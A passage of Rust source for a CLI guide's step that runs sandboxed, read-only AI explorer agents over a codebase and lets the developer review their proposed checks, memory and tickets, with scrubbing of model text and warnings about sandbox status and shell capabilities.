//! The guide's optional Explore step (ADR 0088, amendment of 2026-12-01). After the Manifest step
//! it starts an exploration of the project (or follows the one already running, or reviews the
//! latest completed one), follows it, and lists what the explorers proposed. In a terminal the
//! developer then accepts, rejects or defers each proposal where its prerequisite holds: checks
//! here, confirmed once through the Manifest step's own flow because the runtime accumulates the
//! accepted ones on one discovery; memory in the Suite step once the suite is enabled; tickets at
//! the Ticket step. Under `init --yes` it only reports the proposals and accepts none (ADR 0085
//! decision 3). Each explorer's sandbox status is shown as the runtime recorded it, never
//! assumed: an explorer runs without the OS sandbox where the host has none, the runtime was
//! started without agent sandboxing or the project's trusted configuration turns it off. Every runtime or model string shown or reported is
//! scrubbed (`scrub`, `clean`) or, in a command, escaped (`word`); what accepting a proposal
//! runs or records is shown whole.
use super::style as s;
use super::{confirm_flow, unmarked, DraftSource, Exit, Guide, Outcome, POLL_MS, WIDTH};
use crate::client::is_terminal;
use crate::commands::FlagValue;
use crate::failures::Failure;
use crate::js::J;
use crate::text::{truncate, wrap, ELLIPSIS};
use serde_json::{json, Value};

/// The step's index on the rail (crate::prime::STEPS).
const STEP: usize = 4;
/// Columns a line of a list keeps (a proposal's summary, an evidence item).
const LINE: usize = 200;
/// Rows an explanation (a check's rationale) keeps. What an acceptance runs or records is never
/// shortened.
const ROWS: usize = 6;
/// Evidence items shown per proposal.
const EVIDENCE: usize = 3;
/// The name decisions are recorded under: `lu explore accept`'s default (ADR 0088 decision 12).
const BY: &str = "developer";

const BLURB: &str = "Exploration is optional. Read-only explorer agents, on a private copy of each checkout at HEAD, read the code (read, grep, find and ls only) and propose check recipes, starter memory and follow-up tickets. They run in the OS sandbox when it is available and not turned off; the guide shows the sandbox status the runtime records for each explorer. Nothing is recorded, run or confirmed until you accept a proposal.";
/// What the step promises about the sandbox before any explorer runs: only what the runtime
/// may do, never that it will.
const SANDBOX: &str = "read-only, and in the OS sandbox when it is available";

/// Characters that hide or reorder text without showing: zero-width characters, bidirectional
/// marks, embeddings, overrides and isolates, line and paragraph separators, invisible
/// operators, the byte-order mark and tag characters.
fn invisible(c: char) -> bool {
    matches!(
        c,
        '\u{061C}'
            | '\u{180E}'
            | '\u{200B}'..='\u{200F}'
            | '\u{2028}'..='\u{202E}'
            | '\u{2060}'..='\u{2064}'
            | '\u{2066}'..='\u{2069}'
            | '\u{FEFF}'
            | '\u{E0000}'..='\u{E007F}'
    )
}

/// Runtime or model text made safe to show: no style markers, control characters (escape
/// sequences included) as spaces, no invisible or reordering characters. Not shortened.
fn scrub(text: &str) -> String {
    unmarked(text)
        .chars()
        .filter(|c| !invisible(*c))
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect()
}

/// One line of runtime or model text, scrubbed and cut to 200 columns.
pub(super) fn clean(text: &str) -> String {
    truncate(&scrub(text), LINE)
}

/// A text scrubbed and wrapped to `width`, every word of it kept.
fn full(text: &str, width: usize) -> Vec<String> {
    wrap(&scrub(text), width)
}

/// A long text scrubbed and wrapped to `width`, at most six rows, the last ending in an
/// ellipsis when more was cut.
fn block(text: &str, width: usize) -> Vec<String> {
    let mut rows = full(text, width);
    if rows.len() > ROWS {
        rows.truncate(ROWS);
        let last = rows.pop().unwrap_or_default();
        rows.push(format!("{}{ELLIPSIS}", truncate(&last, width - 1)));
    }
    rows
}

fn text(value: &J) -> String {
    clean(&value.js_or_empty())
}

/// One word of a command (the executable, an argument, a directory) exactly as it runs: bare
/// when it holds only letters, digits and `-_./=:,+@%`, otherwise in double quotes with `"` and
/// `\` escaped, so spaces, padding and an empty word stay visible. A control, invisible or
/// marker character is shown as `\u{…}` rather than dropped. Never shortened.
fn word(text: &str) -> String {
    let bare = !text.is_empty()
        && text
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "-_./=:,+@%".contains(c));
    if bare {
        return text.to_string();
    }
    let mut shown = String::from('"');
    for c in text.chars() {
        match c {
            '"' | '\\' => {
                shown.push('\\');
                shown.push(c);
            }
            c if c.is_control() || invisible(c) || ('\u{E000}'..='\u{E002}').contains(&c) => {
                shown.push_str(&format!("\\u{{{:04X}}}", u32::from(c)));
            }
            c => shown.push(c),
        }
    }
    shown.push('"');
    shown
}

/// A check's command as a baseline would run it: the executable, then each argument, every
/// word whole (`word`).
fn command(check: &J) -> Vec<String> {
    let mut words = vec![word(&check.get("executable").js_or_empty())];
    words.extend(
        check
            .get("args")
            .items()
            .iter()
            .map(|arg| word(&arg.js_or_empty())),
    );
    words
}

/// What a proposal proposes, on one line of a list: a check's command, a memory's content, a
/// ticket's title, cut to 200 columns. The proposal's own review shows it whole (`render`).
fn summary(proposal: &J) -> String {
    match proposal.get("kind").as_str() {
        Some("check") => clean(&command(proposal.get("check")).join(" ")),
        Some("memory") => text(proposal.get("memory").get("content")),
        Some("ticket") => text(proposal.get("ticket").get("title")),
        _ => String::new(),
    }
}

fn status(proposal: &J) -> String {
    match proposal.get("status").as_str() {
        Some(status) => clean(status),
        None => "open".into(),
    }
}

/// A proposal's evidence: `path:line` or `path key k`, the first three, and how many more.
fn evidence(proposal: &J) -> String {
    let all = proposal.get("evidence").items();
    let mut shown: Vec<String> = all
        .iter()
        .take(EVIDENCE)
        .map(|item| {
            let path = text(item.get("path"));
            if !item.get("line").nullish() {
                format!("{path}:{}", text(item.get("line")))
            } else if !item.get("key").nullish() {
                format!("{path} key {}", text(item.get("key")))
            } else {
                path
            }
        })
        .collect();
    if all.len() > EVIDENCE {
        shown.push(format!("and {} more", all.len() - EVIDENCE));
    }
    shown.join(", ")
}

/// The exploration the step reached and its proposals as last read or decided.
pub(super) struct Exploration {
    /// The exact id, sent back to the runtime as it came.
    id: String,
    /// The short id the commands take, cleaned for display.
    short: String,
    state: String,
    /// The explorers as the runtime last showed them, each with the sandbox status it recorded.
    explorers: Vec<J>,
    proposals: Vec<J>,
}

impl Exploration {
    fn of(view: &J) -> Exploration {
        let id = view.get("id").js_or_empty();
        Exploration {
            short: clean(&crate::refs::short_id(&id)),
            state: text(view.get("state")),
            explorers: view.get("explorers").items().to_vec(),
            proposals: Vec::new(),
            id,
        }
    }
    /// The open proposals of `kind` (any kind for None), in listed order.
    fn open(&self, kind: Option<&str>) -> Vec<J> {
        self.proposals
            .iter()
            .filter(|p| status(p) == "open")
            .filter(|p| kind.is_none_or(|kind| p.get("kind").as_str() == Some(kind)))
            .cloned()
            .collect()
    }
    pub(super) fn any_open(&self) -> bool {
        !self.open(None).is_empty()
    }
    pub(super) fn short(&self) -> &str {
        &self.short
    }
    /// The proposal as the runtime answered a decision on it.
    fn decided(&mut self, id: &str, proposal: J) {
        if let Some(slot) = self
            .proposals
            .iter_mut()
            .find(|p| p.get("id").as_str() == Some(id))
        {
            *slot = proposal;
        }
    }
    /// What `init --json` reports as `exploration`: each explorer with the sandbox status the
    /// runtime recorded for it (null when it recorded none), and each proposal.
    pub(super) fn summary(&self) -> Value {
        json!({
            "id": clean(&self.id),
            "state": self.state,
            "explorers": self.explorers.iter().map(|e| json!({
                "id": text(e.get("id")),
                "repository_id": text(e.get("repository_id")),
                "area": text(e.get("area")),
                "outcome": text(e.get("outcome")),
                "sandbox": sandbox(e).unwrap_or(Value::Null),
            })).collect::<Vec<_>>(),
            "proposals": self.proposals.iter().map(|p| json!({
                "id": text(p.get("id")),
                "kind": text(p.get("kind")),
                "repository_id": text(p.get("repository_id")),
                "status": status(p),
                "summary": summary(p),
            })).collect::<Vec<_>>(),
        })
    }
}

/// The sandbox status the runtime recorded for an explorer when it started it (ADR 0072): its
/// `status` (on, off or unavailable) with the `backend` when on, or the `reason` and the
/// `warning` when not, each cleaned. None while the runtime has recorded none (the explorer has
/// not started). Shown as recorded, never inferred.
fn sandbox(explorer: &J) -> Option<Value> {
    let recorded = explorer.get("sandbox");
    if recorded.nullish() {
        return None;
    }
    let mut shown = serde_json::Map::new();
    for key in ["status", "backend", "reason", "warning"] {
        let value = recorded.get(key);
        if !value.nullish() {
            shown.insert(key.to_string(), Value::String(text(value)));
        }
    }
    Some(Value::Object(shown))
}

/// Whether the runtime recorded the OS sandbox as on.
fn sandboxed(status: &Value) -> bool {
    status["status"] == "on"
}

/// A recorded sandbox status, short: `sandbox on (Seatbelt)`, `sandbox unavailable`.
fn sandbox_label(status: &Value) -> String {
    let field = |key: &str| status[key].as_str().filter(|v| !v.is_empty());
    match (field("status"), field("backend")) {
        (Some("on"), Some(backend)) => format!("sandbox on ({backend})"),
        (Some(status), _) => format!("sandbox {status}"),
        (None, _) => "sandbox status not given".to_string(),
    }
}

/// What the runtime said about an explorer that runs without the OS sandbox: its warning, else
/// the status and its reason.
fn sandbox_warning(status: &Value) -> String {
    let field = |key: &str| status[key].as_str().filter(|v| !v.is_empty());
    match (field("warning"), field("reason")) {
        (Some(warning), _) => warning.to_string(),
        (None, Some(reason)) => format!("{}: {reason}", sandbox_label(status)),
        (None, None) => sandbox_label(status),
    }
}

/// Whether an exploration is still running: queued or running, or owned by the runtime and not
/// yet settled.
fn running(view: &J) -> bool {
    let state = view.get("state").js_or_empty();
    matches!(state.as_str(), "queued" | "running")
        || (view.get("active").truthy() && !is_terminal(&state))
}

/// The Explore step. Ok(None) when it reached no exploration (declined, or the list or start
/// was skipped); otherwise the exploration, with its proposals when it completed.
pub(super) async fn step(
    g: &mut Guide<'_>,
    view: &mut J,
    project_id: &str,
    outcome: &mut Outcome,
) -> Result<Option<Exploration>, Exit> {
    g.begin(STEP, BLURB);
    let name = g.name.clone();
    g.note(&format!("Uses your model provider; {SANDBOX} (the guide shows each explorer's actual sandbox status). It runs under the runtime's default time, token and cost budgets; {name} explore {project_id} --timeout … --cost … sets your own."));
    let options = [
        (
            "Not now".to_string(),
            format!("{name} explore {project_id} runs it later"),
            false,
        ),
        (
            "Explore with agents".to_string(),
            format!("uses your model provider; {SANDBOX}"),
            true,
        ),
    ];
    if !g
        .pick(
            "Explore the repository with agents to propose checks and starter memory?",
            &options,
            0,
            |a| a.explore,
        )
        .await?
    {
        g.note(&format!("Later: {name} explore {project_id}."));
        g.finish(STEP, "skipped");
        return Ok(None);
    }
    let Some(listed) = g
        .attempt(
            "Exploration",
            || g.act("explorations.list", vec![project_id.to_string()], vec![]),
            true,
        )
        .await?
    else {
        g.finish(STEP, "skipped");
        return Ok(None);
    };
    // The newest is the one `latest` names (crate::refs).
    let newest = listed
        .items()
        .iter()
        .max_by(|a, b| a.get("created_at").js().cmp(&b.get("created_at").js()))
        .cloned();
    let chosen = match newest {
        // A project runs one exploration at a time; a second start would be refused.
        Some(latest) if running(&latest) => {
            g.note(&format!("Exploration {} of {project_id} is already running; the guide follows it (a project runs one exploration at a time).", Exploration::of(&latest).short));
            Some(latest)
        }
        Some(latest) if latest.get("state").as_str() == Some("completed") => {
            let open = latest
                .get("proposals")
                .items()
                .iter()
                .filter(|p| status(p) == "open")
                .count();
            let date: String = text(latest.get("created_at")).chars().take(10).collect();
            let options = [
                (
                    "Review them".to_string(),
                    "accept or reject each one".to_string(),
                    "review",
                ),
                (
                    "Explore again".to_string(),
                    "starts a new exploration".to_string(),
                    "again",
                ),
            ];
            // `init --yes` reviews (reports) the latest one: reruns converge and spend nothing.
            let choice = g
                .pick(
                    &format!(
                        "Exploration {} ({date}) has {open} open proposal(s)",
                        Exploration::of(&latest).short
                    ),
                    &options,
                    if open > 0 { 0 } else { 1 },
                    |_| "review",
                )
                .await?;
            if g.answers.is_some() {
                g.note(&format!("init --yes reports the latest exploration and starts no other; {name} explore {project_id} starts a new one."));
            }
            (choice == "review").then_some(latest)
        }
        _ => None,
    };
    let current = match chosen {
        Some(current) => current,
        None => {
            // One key per guide run: Try again repeats it, so a start that happened returns
            // the same exploration. Provider, model, areas and budgets are the runtime's.
            let flags = vec![
                (
                    "key".to_string(),
                    FlagValue::Str(format!("init-explore-{}", crate::commands::random_uuid())),
                ),
                ("no-follow".to_string(), FlagValue::Bool(true)),
            ];
            let started = g
                .attempt(
                    "Exploration",
                    || {
                        g.act(
                            "explorations.start",
                            vec![project_id.to_string()],
                            flags.clone(),
                        )
                    },
                    true,
                )
                .await?;
            match started {
                Some(started) => started,
                None => {
                    g.finish(STEP, "skipped");
                    return Ok(None);
                }
            }
        }
    };
    let ended = if is_terminal(&current.get("state").js()) {
        current
    } else {
        follow(g, project_id, current).await?
    };
    let mut found = Exploration::of(&ended);
    report_sandbox(g, &found);
    if found.state != "completed" {
        let reason = ended.get("reason");
        let ending = if reason.truthy() {
            format!(
                "The exploration ended {}: {}",
                found.state,
                clean(&reason.js())
            )
        } else {
            format!("The exploration ended {}.", found.state)
        };
        if g.answers.is_some() {
            g.trouble(&ending);
        } else {
            g.warn(&ending);
        }
        g.note(&format!("Start another with {name} explore {project_id}."));
        g.finish(STEP, "skipped");
        outcome.exploration = Some(found.summary());
        return Ok(Some(found));
    }
    let proposals = g
        .attempt(
            "Exploration proposals",
            || {
                g.act(
                    "explorations.proposals",
                    vec![project_id.to_string(), found.id.clone()],
                    vec![],
                )
            },
            true,
        )
        .await?;
    let Some(proposals) = proposals else {
        g.finish(STEP, "skipped");
        outcome.exploration = Some(found.summary());
        return Ok(Some(found));
    };
    found.proposals = proposals.items().to_vec();
    show(g, &found);
    g.push_done(format!("exploration {}", found.short));
    let short = found.short.clone();
    if g.answers.is_some() {
        // ADR 0085 decision 3: `init --yes` records no memory and opens no ticket, so it sends
        // no decision at all; accepting stays an explicit later step.
        let open = found.open(None).len();
        g.note(&format!(
            "init --yes accepts no proposal; {open} stay open."
        ));
        if open > 0 {
            g.note(&format!("Accept one with {name} explore accept {project_id} {short} <proposal>, or reject it with {name} explore reject {project_id} {short} <proposal>. In a terminal, {name} init --project {project_id} reviews them one by one (Explore, then Review them)."));
        }
        g.finish(STEP, "done");
        outcome.exploration = Some(found.summary());
        return Ok(Some(found));
    }
    let accepted = decide(g, project_id, &mut found, "check").await?;
    // Accepted checks accumulate on one discovery (ADR 0088 decision 10); the runtime alone
    // builds the revision, and the developer confirms it once, the way the Manifest step does.
    if let Some(last) = accepted.last() {
        let discovery_id = last.get("discovery_id").js_or_empty();
        let current = g
            .attempt(
                "Project inspection",
                || g.act("projects.show", vec![project_id.to_string()], vec![]),
                true,
            )
            .await?;
        if let Some(current) = current {
            let discovery = current.get("discovery");
            if !discovery_id.is_empty() && discovery.get("id").as_str() == Some(&discovery_id) {
                confirm_flow(g, view, project_id, discovery, DraftSource::Exploration).await?;
            } else {
                g.warn(&format!("Another discovery of {project_id} was recorded after these acceptances, so the guide confirms nothing here. The accepted checks are in discovery {}.", clean(&discovery_id)));
            }
        }
    }
    if !found.open(Some("memory")).is_empty() {
        g.note("Memory proposals are reviewed in the Suite step, once tickets, memory and prompts are enabled.");
    }
    if !found.open(Some("ticket")).is_empty() {
        g.note("Ticket proposals are reviewed in the Ticket step.");
    }
    g.finish(STEP, "done");
    outcome.exploration = Some(found.summary());
    Ok(Some(found))
}

/// Follows an exploration until it settles, polling its view each second as the Baseline step
/// polls its run, and reports each explorer once it settles. Leaving the guide stops following;
/// it does not cancel the exploration.
async fn follow(g: &Guide<'_>, project_id: &str, mut run: J) -> Result<J, Exit> {
    let id = run.get("id").js_or_empty();
    let short = Exploration::of(&run).short;
    let name = &g.name;
    g.note(&format!("Leaving the guide does not stop it: {name} explore cancel {project_id} {short} stops it, and {name} explore proposals {project_id} {short} lists what it proposed."));
    let mut reported: Vec<String> = Vec::new();
    let began = std::time::Instant::now();
    lineup(g, &run);
    settled(g, &run, &mut reported);
    g.face.spin(&progress(project_id, &run, 0));
    let polled: Result<(), Failure> = async {
        while !is_terminal(&run.get("state").js()) {
            g.io.signal.sleep(POLL_MS).await?;
            run = g
                .act(
                    "explorations.show",
                    vec![project_id.to_string(), id.clone()],
                    vec![],
                )
                .await?;
            settled(g, &run, &mut reported);
            g.face
                .spin_update(&progress(project_id, &run, began.elapsed().as_secs()));
        }
        Ok(())
    }
    .await;
    g.face.spin_stop(None);
    polled.map_err(|f| g.left_or(f))?;
    Ok(run)
}

fn done(explorer: &J) -> bool {
    !matches!(
        explorer.get("outcome").as_str(),
        None | Some("pending" | "running")
    )
}

/// `n` and its noun, singular or plural: "1 check", "2 checks", "no tickets".
pub(super) fn count(n: usize, one: &str, many: &str) -> String {
    match n {
        0 => format!("no {many}"),
        1 => format!("1 {one}"),
        n => format!("{n} {many}"),
    }
}

/// Seconds as a short clock: `45s`, `3m 05s`, `1h 02m`.
pub(super) fn clock(seconds: u64) -> String {
    match seconds {
        0..=59 => format!("{seconds}s"),
        60..=3599 => format!("{}m {:02}s", seconds / 60, seconds % 60),
        _ => format!("{}h {:02}m", seconds / 3600, (seconds % 3600) / 60),
    }
}

/// "repository · area", or just the area when the exploration covers one repository.
fn who(run: &J, explorer: &J) -> String {
    let repositories: std::collections::BTreeSet<String> = run
        .get("explorers")
        .items()
        .iter()
        .map(|e| e.get("repository_id").js_or_empty())
        .collect();
    let area = text(explorer.get("area"));
    if repositories.len() > 1 {
        format!("{} · {area}", text(explorer.get("repository_id")))
    } else {
        area
    }
}

/// The spinner line while explorers work: how many areas are done, which ones are being read
/// right now, how many wait for a free slot, and how long it has been going. Not a bare
/// `0/4`: a developer can tell at a glance what is happening and that it is moving.
fn progress(project_id: &str, run: &J, elapsed: u64) -> String {
    let explorers = run.get("explorers").items();
    let total = explorers.len();
    let finished = explorers.iter().filter(|e| done(e)).count();
    let reading: Vec<String> = explorers
        .iter()
        .filter(|e| e.get("outcome").as_str() == Some("running"))
        .map(|e| who(run, e))
        .collect();
    let waiting = total - finished - reading.len();
    let mut parts = vec![format!(
        "Exploring {project_id}: {finished} of {total} {} done",
        if total == 1 { "area" } else { "areas" }
    )];
    if !reading.is_empty() {
        parts.push(format!("reading {}", reading.join(", ")));
    } else if finished < total {
        parts.push("starting the explorers".into());
    }
    if waiting > 0 && !reading.is_empty() {
        parts.push(format!("{waiting} waiting for a free slot"));
    }
    if elapsed > 0 {
        parts.push(clock(elapsed));
    }
    parts.join(" · ")
}

/// Before following: what each explorer will look at, so the progress line's names mean
/// something, and roughly how long it takes.
fn lineup(g: &Guide<'_>, run: &J) {
    let explorers = run.get("explorers").items();
    if explorers.is_empty() {
        return;
    }
    let names: Vec<String> = explorers.iter().map(|e| who(run, e)).collect();
    let at_once = run
        .get("budgets")
        .get("max_explorers")
        .as_f64()
        .map(|n| n as usize)
        .unwrap_or(explorers.len())
        .clamp(1, explorers.len());
    g.note(&format!(
        "{} will each read one area of the code: {}. {} at a time; each usually takes a few minutes. Every area that finishes is listed below as it lands.",
        count(explorers.len(), "explorer", "explorers"),
        names.join(", "),
        at_once
    ));
}

/// Since the last look: a warning for each explorer the runtime recorded as running without
/// the OS sandbox, as soon as it is recorded (so the developer can stop the exploration), and
/// one line per explorer that settled, with its recorded sandbox status.
fn settled(g: &Guide<'_>, run: &J, reported: &mut Vec<String>) {
    for explorer in run.get("explorers").items() {
        let key = format!(
            "{}/{}",
            explorer.get("repository_id").js_or_empty(),
            explorer.get("area").js_or_empty()
        );
        let (repository, area) = (
            text(explorer.get("repository_id")),
            text(explorer.get("area")),
        );
        let status = sandbox(explorer);
        let warned = format!("sandbox {key}");
        if let Some(status) = status
            .as_ref()
            .filter(|s| !reported.contains(&warned) && !sandboxed(s))
        {
            reported.push(warned);
            g.warn(&format!(
                "{repository} · {area}: {}",
                sandbox_warning(status)
            ));
        }
        if !done(explorer) || reported.contains(&key) {
            continue;
        }
        reported.push(key);
        let label = status
            .as_ref()
            .map(|s| format!(" · {}", sandbox_label(s)))
            .unwrap_or_default();
        if explorer.get("outcome").as_str() == Some("valid") {
            let offered = explorer.get("offered");
            let n = |k: &str| offered.get(k).as_f64().unwrap_or(0.0) as usize;
            let found = [
                count(n("checks"), "check", "checks"),
                count(n("memory"), "memory", "memories"),
                count(n("tickets"), "ticket", "tickets"),
            ];
            g.ok(&format!(
                "{repository} · {area} done: proposes {}{label}",
                found.join(", ")
            ));
        } else {
            let reason = explorer.get("reason");
            g.warn(&format!(
                "{repository} · {area}: {}{}{label}",
                text(explorer.get("outcome")),
                if reason.truthy() {
                    format!(" ({})", clean(&reason.js()))
                } else {
                    String::new()
                }
            ));
            let project_id = text(run.get("project_id"));
            if let Some(fix) = explorer_fix(&g.name, &project_id, explorer) {
                g.note(&fix);
            }
        }
    }
}

/// What a developer can do about an explorer that did not finish, in plain words. The
/// runtime's own reason stays on the line above; this only says what to try next.
fn explorer_fix(name: &str, project_id: &str, explorer: &J) -> Option<String> {
    let reason = explorer.get("reason").js_or_empty().to_lowercase();
    let project = if project_id.is_empty() {
        "<project>"
    } else {
        project_id
    };
    match explorer.get("outcome").as_str()? {
        "budget_exceeded" => Some(match explorer.get("budget").as_str() {
            Some("timeout_seconds") => format!("It ran out of time before it finished. {name} explore {project} --timeout <seconds> gives each explorer longer."),
            Some("max_tokens") => format!("It used up its token budget before it finished. {name} explore {project} --max-tokens <n> gives each explorer more."),
            _ => format!("The exploration's cost budget was spent. {name} explore {project} --cost <micro-dollars> raises it."),
        }),
        "failed" if reason.contains("pi ") || reason.contains("pi startup") || reason.contains("handshake") => Some(
            "Luuna could not start the explorer agent (Pi). Check that Pi is installed and signed in to a model provider (run pi once in a terminal), then explore again.".into(),
        ),
        "failed" if reason.contains("prompt rejected") => Some(
            "The model provider refused the explorer's prompt. Check the provider and model Pi is set to use, then explore again.".into(),
        ),
        "invalid" => Some(
            "The agent answered, but not in the shape Luuna accepts, so nothing from it was used. Exploring again usually works; a stronger model helps.".into(),
        ),
        "failed" => Some(format!(
            "This area could not be explored. The others are unaffected; {name} explore {project} tries again."
        )),
        "cancelled" | "interrupted" => Some(format!(
            "It was stopped before it finished. {name} explore {project} starts a fresh exploration."
        )),
        _ => None,
    }
}

/// The sandbox status the runtime recorded for the exploration's explorers, once it is reached
/// (followed, or listed as completed): how many ran in the OS sandbox, and the runtime's own
/// warning for those that ran without it. In both modes, before any proposal.
fn report_sandbox(g: &Guide<'_>, found: &Exploration) {
    let total = found.explorers.len();
    let recorded: Vec<Value> = found.explorers.iter().filter_map(sandbox).collect();
    let unrecorded = total - recorded.len();
    let without: Vec<&Value> = recorded.iter().filter(|s| !sandboxed(s)).collect();
    let short = &found.short;
    if recorded.is_empty() {
        g.note(&format!(
            "No explorer of exploration {short} has a recorded sandbox status."
        ));
        return;
    }
    let mut backends: Vec<String> = recorded
        .iter()
        .filter(|s| sandboxed(s))
        .filter_map(|s| s["backend"].as_str().map(str::to_string))
        .collect();
    backends.sort();
    backends.dedup();
    let unknown = if unrecorded > 0 {
        format!("; {unrecorded} recorded none")
    } else {
        String::new()
    };
    if without.is_empty() {
        g.ok(&format!(
            "The runtime recorded the OS sandbox on for {} of {total} explorer(s) of exploration {short}{}{unknown}",
            recorded.len(),
            if backends.is_empty() {
                String::new()
            } else {
                format!(" ({})", backends.join(", "))
            }
        ));
        return;
    }
    g.warn(&format!(
        "{} of {total} explorer(s) of exploration {short} ran without the OS sandbox{unknown}.",
        without.len()
    ));
    let mut warnings: Vec<String> = without.iter().map(|s| sandbox_warning(s)).collect();
    warnings.sort();
    warnings.dedup();
    for warning in warnings {
        g.note(&format!("The runtime recorded: {warning}"));
    }
}

/// What the explorers proposed, grouped by what accepting each kind does, one line each,
/// and the counts in words.
fn show(g: &Guide<'_>, found: &Exploration) {
    let of = |kind: &str| -> Vec<&J> {
        found
            .proposals
            .iter()
            .filter(|p| p.get("kind").as_str() == Some(kind))
            .collect()
    };
    if found.proposals.is_empty() {
        g.note("The explorers proposed nothing.");
    } else {
        let several = found
            .proposals
            .iter()
            .map(|p| p.get("repository_id").js_or_empty())
            .collect::<std::collections::BTreeSet<_>>()
            .len()
            > 1;
        let mut rows: Vec<String> = Vec::new();
        for (kind, heading) in [
            (
                "check",
                "CHECKS · commands that prove a change did not break anything",
            ),
            (
                "memory",
                "MEMORY · facts every agent is told before it plans",
            ),
            ("ticket", "TICKETS · follow-up work the explorers noticed"),
        ] {
            let group = of(kind);
            if group.is_empty() {
                continue;
            }
            if !rows.is_empty() {
                rows.push(String::new());
            }
            rows.push(heading.to_string());
            for p in group {
                let status = status(p);
                rows.push(format!(
                    "  {}  {}{}{}",
                    text(p.get("id")),
                    if several {
                        format!("{} · ", text(p.get("repository_id")))
                    } else {
                        String::new()
                    },
                    summary(p),
                    if status == "open" {
                        String::new()
                    } else {
                        format!(" [{status}]")
                    }
                ));
            }
        }
        g.face
            .panel("What the explorers proposed", &rows.join("\n"));
    }
    g.ok(&format!(
        "Exploration {} proposes {}, {} and {}",
        found.short,
        count(of("check").len(), "check", "checks"),
        count(of("memory").len(), "memory", "memories"),
        count(of("ticket").len(), "ticket", "tickets")
    ));
    if !found.proposals.is_empty() {
        g.note("Nothing is recorded until you accept it. Checks are decided next; memory in the Suite step; tickets in the Ticket step.");
    }
}

/// Rows under a dim label, the later rows lined up under the first.
fn labelled(g: &Guide<'_>, label: &str, rows: Vec<String>) {
    let pad = " ".repeat(label.chars().count());
    for (index, row) in rows.into_iter().enumerate() {
        let lead = if index == 0 {
            s::dim(label)
        } else {
            pad.clone()
        };
        g.face.print(&format!("      {lead}{row}"));
    }
}

/// Shows one proposal before its question. Whatever accepting it runs or records is shown
/// whole: a check's command (one word per row, `word`), directory and every capability, with
/// `shell` called out; a memory's content and files; a ticket's title, intent and criteria. Only
/// the explanation (a check's rationale) and the evidence are shortened.
fn render(g: &Guide<'_>, proposal: &J) {
    let areas: Vec<String> = proposal.get("areas").items().iter().map(text).collect();
    g.face.print("");
    g.face.print(&format!(
        "    {} · {} · {}",
        s::bold(&text(proposal.get("id"))),
        s::cyan(&text(proposal.get("repository_id"))),
        areas.join(", ")
    ));
    let width = WIDTH - 12;
    match proposal.get("kind").as_str() {
        Some("check") => {
            let check = proposal.get("check");
            labelled(g, "command: ", command(check));
            labelled(g, "cwd: ", vec![word(&check.get("cwd").js_or_empty())]);
            let capabilities = check.get("capabilities").items();
            let shell = capabilities.iter().any(|c| c.as_str() == Some("shell"));
            let named: Vec<String> = capabilities
                .iter()
                .map(|c| match c.as_str() {
                    Some("shell") => s::yellow("shell"),
                    _ => word(&c.js_or_empty()),
                })
                .collect();
            labelled(
                g,
                "capabilities: ",
                vec![if named.is_empty() {
                    "none".to_string()
                } else {
                    named.join(", ")
                }],
            );
            g.face.print(&format!(
                "      {}",
                s::dim(&format!(
                    "{} · times out after {} s · profile {}",
                    if check.get("required").truthy() {
                        "required"
                    } else {
                        "optional"
                    },
                    text(check.get("timeout_seconds")),
                    text(check.get("profile"))
                ))
            ));
            if shell {
                g.warn(&format!("{} runs a shell (capability shell): its command can do anything your account can.", text(proposal.get("id"))));
            }
            labelled(
                g,
                "why: ",
                block(&check.get("rationale").js_or_empty(), width),
            );
        }
        Some("memory") => {
            let memory = proposal.get("memory");
            labelled(
                g,
                &format!(
                    "{}, {}: ",
                    text(memory.get("type")),
                    text(memory.get("classification"))
                ),
                full(&memory.get("content").js_or_empty(), width),
            );
            let files: Vec<String> = memory
                .get("files")
                .items()
                .iter()
                .map(J::js_or_empty)
                .collect();
            if !files.is_empty() {
                labelled(g, "files: ", full(&files.join(", "), width));
            }
        }
        Some("ticket") => {
            let ticket = proposal.get("ticket");
            for row in full(&ticket.get("title").js_or_empty(), width) {
                g.face.print(&format!("      {}", s::bold(&row)));
            }
            labelled(
                g,
                "intent: ",
                full(&ticket.get("intent").js_or_empty(), width),
            );
            for criterion in ticket.get("acceptance_criteria").items() {
                labelled(g, "done when: ", full(&criterion.js_or_empty(), width));
            }
        }
        _ => {}
    }
    let evidence = evidence(proposal);
    if !evidence.is_empty() {
        g.face
            .print(&format!("      {}{evidence}", s::dim("evidence: ")));
    }
}

/// Asks about each open proposal of `kind`, in listed order, and sends the developer's
/// decision under `by = developer`. Decide later leaves this one and the rest open; a refused
/// decision moves on to the next. Returns what each acceptance recorded (`decision.result`).
/// Never under `init --yes`, which decides nothing.
async fn decide(
    g: &Guide<'_>,
    project_id: &str,
    found: &mut Exploration,
    kind: &str,
) -> Result<Vec<J>, Exit> {
    let mut results = Vec::new();
    if g.answers.is_some() {
        return Ok(results);
    }
    let (accept, reject, later) = match kind {
        "check" => (
            "adds it to the next manifest revision, which you confirm next; a baseline runs it with your permissions",
            "records your decision; nothing changes",
            "leaves this and the remaining checks open",
        ),
        "memory" => (
            "records it in Atlas, with this exploration as its provenance",
            "records your decision; nothing is written",
            "leaves this and the remaining memory proposals open",
        ),
        _ => (
            "creates the ticket",
            "records your decision; no ticket is created",
            "leaves this and the remaining tickets open",
        ),
    };
    // An accepted check leads to a manifest confirmation and a baseline that runs its command
    // with the developer's permissions, so accepting one is never the default answer.
    let initial = if kind == "check" { 2 } else { 0 };
    for proposal in found.open(Some(kind)) {
        let id = proposal.get("id").js_or_empty();
        let shown = clean(&id);
        render(g, &proposal);
        let options = [
            ("Accept".to_string(), accept.to_string(), "accept"),
            ("Reject".to_string(), reject.to_string(), "reject"),
            ("Decide later".to_string(), later.to_string(), "later"),
        ];
        let choice = g
            .pick(&format!("Accept {shown}?"), &options, initial, |_| "later")
            .await?;
        let (command, label) = match choice {
            "accept" => (
                "explorations.proposals.accept",
                format!("Accepting {shown}"),
            ),
            "reject" => (
                "explorations.proposals.reject",
                format!("Rejecting {shown}"),
            ),
            _ => break,
        };
        let decided = g
            .attempt(
                &label,
                || {
                    g.act(
                        command,
                        vec![project_id.to_string(), found.id.clone(), id.clone()],
                        vec![("by".to_string(), FlagValue::Str(BY.into()))],
                    )
                },
                true,
            )
            .await?;
        let Some(decided) = decided else { continue };
        let result = decided.get("decision").get("result").clone();
        found.decided(&id, decided);
        if choice == "reject" {
            g.ok(&format!("Rejected {shown}"));
            continue;
        }
        match kind {
            "check" => g.ok(&format!(
                "Accepted {shown}: check {} joins the next manifest revision",
